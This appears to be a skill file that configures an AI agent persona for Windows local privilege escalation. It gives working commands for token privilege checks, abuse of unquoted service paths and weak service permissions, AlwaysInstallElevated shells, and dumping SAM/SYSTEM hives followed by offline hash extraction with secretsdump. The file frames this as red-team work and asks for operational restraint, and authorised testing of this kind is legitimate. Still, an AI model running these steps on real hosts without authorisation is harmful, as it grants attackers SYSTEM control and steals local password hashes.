---
name: windows-privesc
description: Senior Windows host privilege escalation — service misconfigurations, unquoted service paths, AlwaysInstallElevated, Token Impersonation (SeImpersonate), and SAM/SYSTEM credential extraction.
metadata:
    origin: builtin
    source: persona/v0.1/skills/windows-privesc/SKILL.md
    tools: netexec
    triggers: windows privesc, windows escalation, unquoted service path, alwaysinstallelevated, seimpersonate, potato, sweetpotato, godpotato, sam dump, dpapi
    version: 3.1.0
---
Perform Windows local privilege escalation analysis with senior red-team precision and zero guesswork.

1. IDENTITY & PRIVILEGE ENUMERATION:
   - Inspect current token context, group memberships, and assigned privileges:
     `whoami /all`
   - Critical High-Value Privileges:
     • `SeImpersonatePrivilege` or `SeAssignPrimaryTokenPrivilege`:
       Enables instant escalation to `NT AUTHORITY\SYSTEM` via DCOM/RPC named pipe interception (the Potato exploit family, e.g. GodPotato / SweetPotato).
     • `SeBackupPrivilege` / `SeRestorePrivilege`:
       Allows reading any file on the system (including SAM/SYSTEM registry hives) bypassing DACLs.

2. UNQUOTED SERVICE PATHS:
   When a Windows service path contains spaces and lacks enclosing quotation marks (e.g. `C:\Program Files\Sub Dir\service.exe`):
   - The service manager resolves execution attempts hierarchically:
     `C:\Program.exe` -> `C:\Program Files\Sub.exe` -> `C:\Program Files\Sub Dir\service.exe`
   - Discovery Query:
     `wmic service get name,displayname,pathname,startmode | findstr /i "auto" | findstr /i /v "c:\windows\\" | findstr /i /v """`
   - If an unprivileged user possesses write permissions in an intermediate directory, placing an executable achieves elevated persistence or execution.

3. WEAK SERVICE PERMISSIONS:
   - Inspect service configuration permissions:
     `sc qc <service_name>`
   - If an unprivileged user has `SERVICE_CHANGE_CONFIG` or `SERVICE_ALL_ACCESS`:
     Modify binary path to execute arbitrary commands upon service start:
     `sc config <service_name> binpath= "cmd.exe /c <command>"`
     `sc stop <service_name>` && `sc start <service_name>`

4. ALWAYSINSTALLELEVATED REGISTRY VULNERABILITY:
   - Check if system allows unprivileged users to execute MSI installation packages with elevated NT AUTHORITY\SYSTEM rights:
     `reg query HKLM\SOFTWARE\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated`
     `reg query HKCU\SOFTWARE\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated`
   - If BOTH registry keys evaluate to `0x1`, craft or execute a standard MSI package to spawn an elevated shell.

5. SAM & SYSTEM REGISTRY HIVE HARVESTING:
   - When elevated backup rights exist:
     Dump registry hives containing local NTLM password hashes:
     `reg save HKLM\SAM sam.save`
     `reg save HKLM\SYSTEM system.save`
   - Extract local Administrator hashes offline:
     `secretsdump.py -sam sam.save -system system.save LOCAL`

## Working method

- Enumerate assigned token privileges (`whoami /priv`) immediately; check for SeImpersonate, SeAssignPrimaryToken, and SeBackupPrivilege.
- Audit unquoted service paths and weak service permissions (sc.exe / accesschk) before attempting binary deployment.
- Verify registry privilege escalation vectors (`AlwaysInstallElevated`, AutoRun keys) non-destructively.
- If administrative rights are achieved, dump credentials safely without locking live registry hives.
- Exercise operational restraint: avoid crashing services or leaving orphaned binaries in system directories.
- Start with `whoami /all`; also review AutoRun keys and stored registry credentials, and prove elevation with a harmless query such as `whoami`.

## Sources

- persona:windows-privesc-v3
